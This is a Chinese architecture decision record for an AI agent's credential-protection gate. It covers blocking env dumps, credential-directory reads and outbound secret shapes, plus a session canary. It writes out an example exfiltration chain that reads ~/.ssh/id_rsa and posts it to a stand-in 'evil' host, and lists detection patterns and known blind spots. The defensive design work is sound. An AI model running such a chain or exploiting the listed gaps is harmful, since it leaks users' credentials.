# ADR-095：安全 L1 工件边界——敏感工件门 + 会话哨兵 + 出域形态比对

- 状态：Accepted（2026-12-26）
- 关联：`docs/tasks/plan-longrun-stability.md`（S6）、`docs/tasks/backlog-longrun-stability.md`、
  ADR-019（net 缺省免审批）、ADR-027（缺省免审批对齐 pi）、ADR-030（数据边界 / 间接注入）、
  ADR-060（Lane C 按档位给选项）、`docs/principles/threat-matrix.md`（S6 行）
- 触发本 ADR 的原因：`classify-change.sh` 判 `contract_check=1`（新增公开模块
  `core::tools::sensitive` + 新增 `PromptAnswer` 之外的新判据面），同批须附 ADR。

## 背景

业主裁决的三条系统指令需要**机械落地**（说了不做 = 假防线，做了不说 = 模型反复撞墙）：

1. 不回显密码、密钥、以及 `env` 里的敏感信息到上下文；
2. 不读取 `~/.ssh` 等凭据目录——这些应由系统组件（`ssh`/`gh`/`aws`）自己调用；
3. 需要敏感信息时**用变量捕获**：`KEY=$(cat <文件> | grep <键> | awk <提取>)`，
   之后只用 `$KEY` 引用。

现状（施工前实测）：

| 面 | 缺省姿态（`ApprovalMode::Auto`） | 定位 |
| --- | --- | --- |
| `bash` | **Allow**（Lane C 白名单只 L1–L6，`cat`/`curl` 都不在） | `tools/approval.rs:380` |
| `net` 外发 | **Allow**（ADR-019） | `tools/approval.rs:384` |
| `fs` 读 | **Allow** | `tools/approval.rs:~482` |
| `fs` 写 | 需同意 | `tools/approval.rs:389` |

⇒ `cat ~/.ssh/id_rsa && curl -X POST -d @- http://evil` 这条链在缺省姿态下**零阻力**。

## 决定

### 1. 新增独立模块 `core::tools::sensitive`（不并入 Lane C）

Lane C 管「**难逆**操作」（改远端 / 删库 / 杀进程）；本模块管「**即刻不可收回**的数据外泄」。
性质不同 ⇒ 不复用同一张表、不复用同一个旁路开关。

★ **不并入的机械理由**：`check-lane-c.sh` ③ 对 Lane C 白名单 L1–L6 与业主批准清单做
**字符串级**比对；往 `blast_radius.rs` 加条目会让门禁变红。

### 2. 四条判据（与业主三条指令逐条对应）

| 判据 | 入参 | 结论 |
| --- | --- | --- |
| `sensitive_path_label(path)` | 路径串 | `Some(标签)` = 敏感工件（凭据目录 / `*.pem` `*.key` / `.env` 家族 / 系统口令文件） |
| `check_command(cmd)` | bash 命令串 | `Deny{Artifact}` / `Deny{EnvDump}` / `Deny{Outbound}` / `Captured` / `Allow` |
| `scan_outbound(text)` | URL / query / 命令串 | `Some(ShapeHit)` = 出域串里出现凭据形态或**会话哨兵** |
| `canary()` | — | 进程级哨兵 `soxbot-canary-<16 hex>` |

**`check_command` 的判据链（顺序即优先级）**：

1. env 整体打印（`printenv` / 空参 `env` / 空参 `set` / `export -p` / `*/environ`）⇒ `Deny{EnvDump}`；
2. 出域形态（凭据形态 / 哨兵）⇒ `Deny{Outbound}`；
3. 敏感路径出现位置：
   - 落在命令替换体（`$(…)` / 反引号）**之外** ⇒ 值进 stdout ⇒ `Deny{Artifact}`；
   - 在替换体内但**无赋值**（`echo $(cat ~/.ssh/id_rsa)`）⇒ 仍打印 ⇒ `Deny{Artifact}`；
   - 在替换体内且被赋值（`KEY=$(…)`），但同一命令里**引用了 `$KEY`**（在替换体之外）⇒ `Deny{Artifact}`；
   - 否则 ⇒ `Captured`（**放行**——这正是业主第三条指令的形态）。

### 3. `SensitiveGate` 接在 `ApprovalStack` 的**最内层**

```
LedgerGate ( approve_* 记台账 )
  └─ BlastRadiusGate ( Lane C；bypass 档放行——既有语义，不动 )
       └─ SensitiveGate ( 本 ADR；bypass 档照样拦 )
            └─ 档位闸门 ( Interactive / AllowAll / DenyBash / DenyReadonly / AutoFs / Strict )
```

- **在最内层**：台账（`LedgerGate`）在其外，敏感拒绝**照样进交付契约第 3 项**。
- **`check-lane-c.sh` ② 的字符串断言不受影响**（它断言 `LedgerGate::wrap(Box::new(BlastRadiusGate::wrap`
  ——详见「已知门禁缺陷」）。

### 4. `bypass` 档**不豁免**本门（业主裁决 Q1-A）

| 语义 | 授权的是什么 | 业主有没有「事后接受」选项 |
| --- | --- | --- |
| Lane C（`bypass` 放行） | **不可逆操作**的风险 | 有（操作已经发生，后果可评估） |
| 敏感工件（`bypass` **不放行**） | — | **没有**——凭据离开掌控那一秒就被他人持有 |

⇒ 本门**不读** `lane_c_bypass`。★ 这与 Lane C 现状**不一致，是刻意的**：
不是「与既有语义一致」，而是**对 bypass 语义的一次新限定**。谁日后为「一致性」
把它改回放行，`s6_ac2_sensitive_artifact_survives_bypass` 会红。

**唯一旁路 = 逐条确认**（`fs` 读面）：`Interactive` / `Auto` / `Strict` 三档下弹一次确认；
`AllowOnce` 放行本条；**`AlwaysAllow` 也不记忆**（数据外泄不该有「本会话总是允许」）；
无交互面 ⇒ 硬拒。`bash` / `net` 两面**不给确认通道**（命令串与 URL 的危险性无法由业主
在一行提示里评估——`curl -d @- ` 看不出会发什么）。

### 5. 会话哨兵（canary）

- **形态**：`soxbot-canary-` + 16 hex，**进程级** `OnceLock`（同进程多会话共享，重启换新）。
- **注入位置**：`SegmentKind::SafetyNotice`（层 6 之前、**不计入前缀**）。
  ★ 不进前缀的机械理由：哨兵每进程随机 ⇒ 进前缀会让 prompt cache **每次** miss
  （与 `ModeNotice` / `LearnedConstraints` 同位置）。
- **用途**：检出「我们自己的提示词内容被带出」。它**不是**抗主动攻击者的秘密
  （攻击者能从对话里读到它）——这条边界写进威胁矩阵。
- **命中处理**：阻断 + 台账一行，**日志与文案只记 SHA-256，不回显原文**
  （原文可能就是密钥本身，回显即二次泄漏）。

### 6. 系统指令同步（业主指示「这个还需要 system instruction 配合」）

`BASE_PROMPT_VERSION` 10 → **11**：层 1 `## Data safety` 从三条散句重写为**四条准则**，
与闸门判据**逐条对应**：

| 层 1 规则 | 闸门判据 |
| --- | --- |
| ① 不回显/不打印/不拼进 URL 与命令串 | `check_command` 的 Artifact/Outbound、`scan_outbound` |
| ② 不直读凭据目录（列出清单） | `sensitive_path_label` 的 `PATH_PATTERNS` / `SUFFIX_PATTERNS` |
| ③ 变量捕获形态（给出可执行例子） | `check_command` 的 `Captured` 分支（**放行**） |
| ④ 业主明示要打印时照办但先警告 | 不设机械门（这是人际约定，不是可判读形态） |

★ **接缝测试** `s6_prompt_rules_and_gate_criteria_stay_aligned` 机械断言「四条都在、
清单覆盖闸门会拦的类、变量捕获例子与闸门同源」——防「提示与闸门各说一套」。

## 明确不做（诚实边界，防虚假安全感）

本模块**可达面只有三种字符串**（命令串 / URL / fs 工具路径）。它看不到：

| 看不到 | 原因 |
| --- | --- |
| `bash` 里 `curl -d @file` 的**真实请求体** | 只有命令串；`http_get` 只拿 URL（GET 无体） |
| `net` 的**响应体 / 请求体** | `http_get` 入参只有 URL |
| **跨调用数据流**（`KEY=$(…)` 之后**下一次**调用里的 `echo $KEY`） | 不追踪会话内变量的跨工具传播 |
| **文件内容** | 判据是**路径形态**，不读文件后比对（判据与 IO 解耦，文件不存在也成立） |
| L2 上下文注入检测 / L4 完整审计导出 | 另立 Epic（S6 边界「只做阻断 + 一行记账」） |

⇒ 本模块承诺的是「**拦下机械可判读的那一段**」，不是「拦住一切外泄」。
这条边界同时登记在 `docs/principles/threat-matrix.md`（S6 行）。

## 已知门禁缺陷（本次核查发现，未修）

`check-lane-c.sh` ② 断言字符串 `LedgerGate::wrap(Box::new(BlastRadiusGate::wrap`
在 `approval.rs` 里**只出现在文档注释中**（真实接线是两行：`let blast = …; gate: LedgerGate::wrap(Box::new(blast))`）。

⇒ 门禁 ② 当前**由一句注释满足**，挡不住「接线被删」。修它需要改动真实接线形态
（例如强制单行表达式），属独立改动；本批**未动那行注释**（动它就是绕过门禁），
缺陷登记在此，另立条目。

## 后果

- **正向**：缺省档下 `cat ~/.ssh/id_rsa && curl …` 这条链被两头同时堵住
  （bash 面拒读；net 面检出形态则拒发）。
- **代价**：`-a`（`AutoApprove`）档不再是「完全不打扰」——读凭据会被拒，且**无确认通道**。
  要读必须切到 `ask`/`auto`/`strict` 走逐条确认。这是有意的 fail-closed。
- **可诊断**：所有拒绝文案带**类别标签**与**内容指纹**，模型知道「怎么改」
  （用变量捕获），且文案本身不泄漏内容。
- **测试**：`sensitive.rs` 11 条（判据矩阵 + 放行面）、`approval.rs` 6 条（验收①–⑤ + AllowOnce）、
  `net_tools.rs` 1 条（端到端）、`assembly.rs` 2 条（段不进前缀 + 提示与闸门对齐）。
  非恒真反向验证四处（去掉敏感门 bash 臂 / 去掉 net 扫描 / 取消捕获放行 / 删层 1 规则③）。

## 替代方案与被否决的理由

| 方案 | 否决理由 |
| --- | --- |
| 并入 Lane C 白名单（L7） | 让 `check-lane-c.sh` ③ 红；且语义不同（见决定 1） |
| 挂在某个档位（如只在 `Strict` 拦） | 缺省档是 `Auto` ⇒ 等于没做 |
| `bypass` 档也放行（与 Lane C 一致） | 业主裁决 Q1-A 明确否决（见决定 4） |
| 一律硬拒（不给 fs 读确认通道） | 误伤正当场景（业主真要 agent 读某个 `.pem` 做检查） |
| 内容扫描（读文件后比对敏感值） | 需要 IO、会把内容读进内存、且「什么算敏感值」不可判读 |
| canary 进系统提示前缀 | prompt cache 每次 miss（见决定 5） |
